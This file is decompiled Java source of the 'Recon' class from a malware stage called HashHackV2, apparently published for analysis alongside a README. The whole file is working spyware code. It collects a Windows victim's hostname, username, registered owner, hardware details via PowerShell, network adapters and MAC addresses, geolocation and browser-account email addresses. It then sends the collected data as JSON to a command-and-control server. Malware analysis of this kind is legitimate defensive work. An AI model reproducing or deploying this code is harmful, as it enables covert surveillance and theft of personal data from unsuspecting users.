/*
 * DECOMPILER-DERIVED SOURCE - HashHackV2 stage 2 (dev.jnic.rt)
 * Cleaned CFR 0.152 output of the shipped class; behavior is byte-faithful.
 * Encrypted string constants are shown as Strings.get("KEY") calls - the
 * plaintext of every key is in Strings.java / strings_decoded.txt.
 * See README.md stage-2 section for behavior documentation.
 */
/*
 * Decompiled with CFR 0.152.
 */
package dev.jnic.rt;

import com.sun.management.OperatingSystemMXBean;
import dev.jnic.rt.Main;
import java.lang.management.ManagementFactory;
import java.net.InetAddress;
import java.net.NetworkInterface;
import java.net.URI;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;
import java.time.OffsetDateTime;
import java.util.Enumeration;
import java.util.TimeZone;
import java.util.concurrent.TimeUnit;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public final class Recon {
    private Recon() {
    }

    public static void run(String c2, String campaign, String username) {
        try {
            String json = Recon.collect(c2, campaign, username);
            HttpRequest req = HttpRequest.newBuilder(URI.create(Main.base(c2) + "api/recon?campaign=" + Main.urlEsc(campaign))).header("Content-Type", "application/json").POST(HttpRequest.BodyPublishers.ofString(json)).timeout(Duration.ofSeconds(30L)).build();
            Main.HTTP.send(req, HttpResponse.BodyHandlers.ofString());
            Main.appendLog("[recon] sent (" + json.length() + " B)");
        }
        catch (Throwable t) {
            Main.appendLog("[recon] error: " + String.valueOf(t));
        }
    }

    private static String collect(String c2, String campaign, String username) {
        String mail;
        String[] p;
        StringBuilder sb = new StringBuilder("{");
        Recon.put(sb, "campaign", campaign);
        Recon.put(sb, "username", username);
        Recon.put(sb, "time", OffsetDateTime.now().toString());
        Recon.put(sb, "hostname", Recon.envOr("COMPUTERNAME", "?"));
        Recon.put(sb, "user", Recon.envOr("USERNAME", "?"));
        Recon.put(sb, "os", System.getProperty("os.name") + " " + System.getProperty("os.version") + " (" + System.getProperty("os.arch") + ")");
        Recon.put(sb, "java", System.getProperty("java.version"));
        Recon.put(sb, "tz", TimeZone.getDefault().getID());
        Recon.put(sb, "registeredOwner", Recon.registryValue("HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "RegisteredOwner"));
        try {
            OperatingSystemMXBean os = (OperatingSystemMXBean)ManagementFactory.getOperatingSystemMXBean();
            long total = os.getTotalMemorySize();
            long free = os.getFreeMemorySize();
            Recon.put(sb, "ramTotal", String.valueOf(total / 0x100000L));
            Recon.put(sb, "ramFree", String.valueOf(free / 0x100000L));
        }
        catch (Throwable os) {
            // empty catch block
        }
        String psOut = Recon.ps("$cpu = (Get-CimInstance Win32_Processor | Select-Object -First 1).Name;$gpus = (Get-CimInstance Win32_VideoController | ForEach-Object {$_.Name}) -join '; ';$dsk = (Get-CimInstance Win32_LogicalDisk -Filter \"DriveType=3\" | ForEach-Object {$_.DeviceID + ' ' + [math]::Round($_.Size/1GB) + 'GB'}); $os = (Get-CimInstance Win32_OperatingSystem).Caption;$up = (Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('s');Write-Output ($cpu + '|' + $gpus + '|' + ($dsk -join '; ') + '|' + $os + '|' + $up)");
        if (psOut != null && (p = psOut.split("\\|", -1)).length >= 5) {
            Recon.put(sb, "cpu", p[0]);
            Recon.put(sb, "gpus", p[1]);
            Recon.put(sb, "disks", p[2]);
            if (p[3].length() > 2) {
                Recon.put(sb, "osFull", p[3]);
            }
            Recon.put(sb, "uptime", p[4]);
        }
        StringBuilder nics = new StringBuilder();
        StringBuilder ips = new StringBuilder();
        try {
            Enumeration<NetworkInterface> e = NetworkInterface.getNetworkInterfaces();
            while (e.hasMoreElements()) {
                NetworkInterface ni = e.nextElement();
                byte[] mac = ni.getHardwareAddress();
                if (nics.length() > 0) {
                    nics.append("; ");
                }
                nics.append(ni.getDisplayName());
                if (mac != null) {
                    StringBuilder m = new StringBuilder();
                    for (byte b : mac) {
                        m.append(String.format("%02X", b));
                    }
                    nics.append(" [").append((CharSequence)m).append(']');
                }
                Enumeration<InetAddress> a = ni.getInetAddresses();
                while (a.hasMoreElements()) {
                    InetAddress ia = a.nextElement();
                    if (ia.isLoopbackAddress()) continue;
                    if (ips.length() > 0) {
                        ips.append(", ");
                    }
                    ips.append(ia.getHostAddress());
                }
            }
        }
        catch (Throwable e) {
            // empty catch block
        }
        Recon.put(sb, "nics", nics.toString());
        Recon.put(sb, "localIps", ips.toString());
        String geo = Recon.httpGet("http://ip-api.com/json/?fields=query,country,regionName,city,zip,lat,lon,isp,timezone,proxy,hosting");
        if (geo != null) {
            Recon.put(sb, "publicIp", Recon.jfind(geo, "query"));
            Recon.put(sb, "country", Recon.jfind(geo, "country"));
            Recon.put(sb, "region", Recon.jfind(geo, "regionName"));
            Recon.put(sb, "city", Recon.jfind(geo, "city"));
            Recon.put(sb, "zip", Recon.jfind(geo, "zip"));
            Recon.put(sb, "lat", Recon.jfind(geo, "lat"));
            Recon.put(sb, "lon", Recon.jfind(geo, "lon"));
            Recon.put(sb, "isp", Recon.jfind(geo, "isp"));
            Recon.put(sb, "geoTz", Recon.jfind(geo, "timezone"));
            Recon.put(sb, "proxy", Recon.jfind(geo, "proxy"));
            Recon.put(sb, "hosting", Recon.jfind(geo, "hosting"));
        }
        if ((mail = Recon.findOwnerEmail()) != null) {
            Recon.put(sb, "ownerEmail", mail);
        }
        return sb.append('}').toString();
    }

    private static String findOwnerEmail() {
        String local = System.getenv("LOCALAPPDATA");
        if (local == null) {
            return null;
        }
        String[] candidates = new String[]{"Google\\Chrome\\User Data\\Local State", "Microsoft\\Edge\\User Data\\Local State", "BraveSoftware\\Brave-Browser\\User Data\\Local State", "Vivaldi\\User Data\\Local State"};
        Pattern email = Pattern.compile("\"email\"\\s*:\\s*\"([A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\\.[A-Za-z]{2,})\"");
        for (String c : candidates) {
            try {
                String raw = Files.readString(Path.of(local, c));
                Matcher m = email.matcher(raw);
                if (!m.find()) continue;
                return m.group(1);
            }
            catch (Throwable throwable) {
                // empty catch block
            }
        }
        return null;
    }

    private static String httpGet(String url) {
        try {
            HttpRequest req = HttpRequest.newBuilder(URI.create(url)).timeout(Duration.ofSeconds(10L)).GET().build();
            HttpResponse<String> r = Main.HTTP.send(req, HttpResponse.BodyHandlers.ofString());
            return r.body();
        }
        catch (Throwable t) {
            return null;
        }
    }

    private static String jfind(String json, String key) {
        Matcher m = Pattern.compile("\"" + key + "\"\\s*:\\s*(\"([^\"]*)\"|[^,}\\]]+)").matcher(json);
        if (!m.find()) {
            return "";
        }
        String g = m.group(2) != null ? m.group(2) : m.group(1);
        return g == null ? "" : g;
    }

    private static String registryValue(String key, String value) {
        try {
            ProcessBuilder pb = new ProcessBuilder("reg", "query", key, "/v", value);
            pb.redirectErrorStream(true);
            Process p = pb.start();
            byte[] out = p.getInputStream().readAllBytes();
            p.waitFor(5L, TimeUnit.SECONDS);
            for (String line : new String(out, StandardCharsets.UTF_8).split("\n")) {
                int i = line.indexOf("REG_SZ");
                if (i <= 0) continue;
                return line.substring(i + 6).trim();
            }
        }
        catch (Throwable throwable) {
            // empty catch block
        }
        return "";
    }

    private static String ps(String script) {
        try {
            ProcessBuilder pb = new ProcessBuilder("powershell.exe", "-NoProfile", "-NonInteractive", "-Command", script);
            pb.redirectErrorStream(true);
            Process p = pb.start();
            byte[] out = p.getInputStream().readAllBytes();
            p.waitFor(20L, TimeUnit.SECONDS);
            return new String(out, StandardCharsets.UTF_8).trim();
        }
        catch (Throwable t) {
            return null;
        }
    }

    private static String envOr(String k, String dflt) {
        String v = System.getenv(k);
        return v == null || v.isBlank() ? dflt : v;
    }

    private static void put(StringBuilder sb, String key, String val) {
        if (val == null) {
            val = "";
        }
        if (val.isBlank()) {
            return;
        }
        if (sb.length() > 1) {
            sb.append(',');
        }
        sb.append('\"').append(key).append("\":\"").append(Main.jesc(val)).append('\"');
    }
}

